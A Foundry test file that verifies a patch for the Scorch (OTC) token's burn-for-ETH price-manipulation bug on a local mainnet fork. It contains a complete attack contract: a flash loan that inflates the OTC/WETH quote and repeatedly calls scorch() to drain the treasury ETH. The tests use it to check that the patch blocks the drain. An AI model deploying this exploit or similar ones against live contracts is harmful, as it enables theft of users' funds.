// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the Scorch (OTC) burn-for-ETH price manipulation (Feb 2025).
//
// The fix (patch/fix.diff): scorch() reads the OTC/WETH pair's blockTimestampLast and
// reverts if the pair's reserves were updated in the current block, so the
// getAmountsOut() quote can only use reserves fixed in an earlier block. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/Scorch.sol)
// compiled with the on-chain contract's exact compiler settings, immutables carried
// over; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-02-Scorch_exp --match-path test/Scorch_patch.sol -vv

address constant SCORCH = 0xA3D0e72c8A2fE9127A77412BF34bEe5e4945bd49;
address constant V2_ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
address constant V3_FLASH_POOL = 0xE0554a476A092703abdB3Ef35c80e0D76d32939F;
address constant WETH_ADDR = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant OTC_WETH_PAIR = 0xbB67277F05f9954263422C8d45494035e11cDD01;

interface IScorchToken {
    function scorch(uint256 amount) external returns (bool);
    function getEthOut(uint256 amount) external view returns (uint256);
    function balanceOf(address account) external view returns (uint256);
    function totalBurned() external view returns (uint256);
}

interface IPairReserves {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

/// The attack from test/Scorch_exp.sol (the same steps as the Playground's ScorchDrain),
/// moved into its own contract so it can run against both versions. The ETH it ends with
/// stays in this contract.
contract ScorchAttacker {
    IUniswapV3Flash private constant flashPool = IUniswapV3Flash(V3_FLASH_POOL);
    IUniswapV2Router private constant router = IUniswapV2Router(payable(V2_ROUTER));
    IScorchToken private constant scorchToken = IScorchToken(SCORCH);
    IERC20 private constant otc = IERC20(SCORCH);
    IWETH private constant weth = IWETH(payable(WETH_ADDR));

    function run() external {
        flashPool.flash(address(this), 0, 4 ether, "");
        uint256 remainingWeth = weth.balanceOf(address(this));
        if (remainingWeth > 0) weth.withdraw(remainingWeth);
    }

    function uniswapV3FlashCallback(uint256, uint256 fee1, bytes calldata) external {
        require(msg.sender == V3_FLASH_POOL, "unexpected callback");

        // step 1: buy OTC and inflate the OTC/WETH quote used by scorch().
        weth.approve(V2_ROUTER, type(uint256).max);
        otc.approve(V2_ROUTER, type(uint256).max);
        address[] memory buyPath = new address[](2);
        buyPath[0] = WETH_ADDR;
        buyPath[1] = SCORCH;
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(4 ether, 0, buyPath, address(this), block.timestamp);

        // step 2: repeatedly burn OTC while the manipulated quote drains Scorch's ETH.
        address[] memory quotePath = new address[](2);
        quotePath[0] = SCORCH;
        quotePath[1] = WETH_ADDR;
        for (uint256 i = 0; i < 8; i++) {
            uint256 availableEth = SCORCH.balance;
            if (availableEth < 0.01 ether) break;
            uint256 targetReward = 0.097 ether;
            if (targetReward > availableEth) targetReward = (availableEth * 95) / 100;
            uint256 burnAmount = router.getAmountsIn(targetReward, quotePath)[0];
            scorchToken.scorch(burnAmount);
        }

        // step 3: sell remaining OTC to WETH and wrap the ETH rewards from scorch().
        address[] memory sellPath = new address[](2);
        sellPath[0] = SCORCH;
        sellPath[1] = WETH_ADDR;
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            otc.balanceOf(address(this)), 0, sellPath, address(this), block.timestamp
        );
        if (address(this).balance > 0) weth.deposit{value: address(this).balance}();

        // step 4: repay the WETH flash loan.
        weth.transfer(V3_FLASH_POOL, 4 ether + fee1);
    }

    receive() external payable {}
}

contract ScorchPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xa3d0e72c8a2fe9127a77412bf34bee5e4945bd49.hex";
    IScorchToken constant OTC = IScorchToken(SCORCH);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 21_822_423);
        vm.label(SCORCH, "Scorch OTC");
        vm.label(OTC_WETH_PAIR, "OTC/WETH pair");
        vm.label(V2_ROUTER, "Uniswap V2 Router");
        vm.label(V3_FLASH_POOL, "Uniswap V3 Flash Pool");
        vm.label(WETH_ADDR, "WETH");
    }

    function _applyPatch() internal {
        vm.etch(SCORCH, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _reserves() internal view returns (uint112 r0, uint112 r1) {
        (r0, r1,) = IPairReserves(OTC_WETH_PAIR).getReserves();
    }

    /// Control: the unpatched scorch() pays out the treasury at the manipulated quote.
    function test_vulnerable_treasuryDrained() public {
        uint256 treasuryBefore = SCORCH.balance;
        ScorchAttacker attacker = new ScorchAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: Scorch ETH before", treasuryBefore, 18);
        emit log_named_decimal_uint("vulnerable: Scorch ETH after", SCORCH.balance, 18);
        emit log_named_decimal_uint("vulnerable: attacker profit", address(attacker).balance, 18);
        assertGt(address(attacker).balance, 0.1 ether, "attacker should profit");
        // 0.74 ETH paid out by eight burns; the sell leg's tax swap sends some ETH back.
        assertLt(SCORCH.balance + 0.5 ether, treasuryBefore, "treasury should be drained");
    }

    /// The patched contract: the same attack reverts at the first scorch() and nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 treasuryBefore = SCORCH.balance;
        uint256 burnedBefore = OTC.totalBurned();
        (uint112 r0, uint112 r1) = _reserves();

        ScorchAttacker attacker = new ScorchAttacker();
        vm.expectRevert(bytes("pair reserves moved this block"));
        attacker.run();

        emit log_named_decimal_uint("patched: Scorch ETH before", treasuryBefore, 18);
        emit log_named_decimal_uint("patched: Scorch ETH after", SCORCH.balance, 18);
        emit log_named_decimal_uint("patched: attacker balance", address(attacker).balance, 18);
        assertEq(SCORCH.balance, treasuryBefore, "treasury keeps its ETH");
        assertEq(address(attacker).balance, 0, "attacker gains nothing");
        assertEq(OTC.totalBurned(), burnedBefore, "nothing burned");
        (uint112 r0After, uint112 r1After) = _reserves();
        assertEq(r0After, r0, "pair reserve0 unchanged");
        assertEq(r1After, r1, "pair reserve1 unchanged");
    }

    /// An honest holder still burns OTC for the quoted ETH when the pair has not moved this block.
    function test_patched_burnPaysQuote() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = 50_000 ether; // 50,000 OTC
        deal(SCORCH, alice, amount);

        uint256 quote = OTC.getEthOut(amount);
        uint256 treasuryBefore = SCORCH.balance;
        vm.prank(alice);
        assertTrue(OTC.scorch(amount));

        emit log_named_decimal_uint("patched: ETH paid for 50,000 OTC", alice.balance, 18);
        assertGt(quote, 0);
        assertEq(alice.balance, quote, "paid the quoted ETH");
        assertEq(SCORCH.balance, treasuryBefore - quote, "treasury paid the quote");
        assertEq(OTC.balanceOf(alice), 0, "OTC burned");
    }

    /// A holder who trades on the pair can burn from the next block on, at that block's quote.
    function test_patched_burnAfterTradeWaitsOneBlock() public {
        _applyPatch();
        address bob = makeAddr("bob");
        vm.deal(bob, 0.05 ether);
        address[] memory path = new address[](2);
        path[0] = WETH_ADDR;
        path[1] = SCORCH;
        vm.prank(bob);
        IUniswapV2Router(payable(V2_ROUTER)).swapExactETHForTokensSupportingFeeOnTransferTokens{value: 0.05 ether}(
            0, path, bob, block.timestamp
        );
        uint256 otcBought = OTC.balanceOf(bob);
        assertGt(otcBought, 0);

        vm.prank(bob);
        vm.expectRevert(bytes("pair reserves moved this block"));
        OTC.scorch(otcBought);

        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 12);
        uint256 quote = OTC.getEthOut(otcBought);
        vm.prank(bob);
        assertTrue(OTC.scorch(otcBought));
        emit log_named_decimal_uint("patched: next-block burn paid", bob.balance, 18);
        assertEq(bob.balance, quote, "next-block burn pays the quote");
        assertEq(OTC.balanceOf(bob), 0, "OTC burned");
    }
}
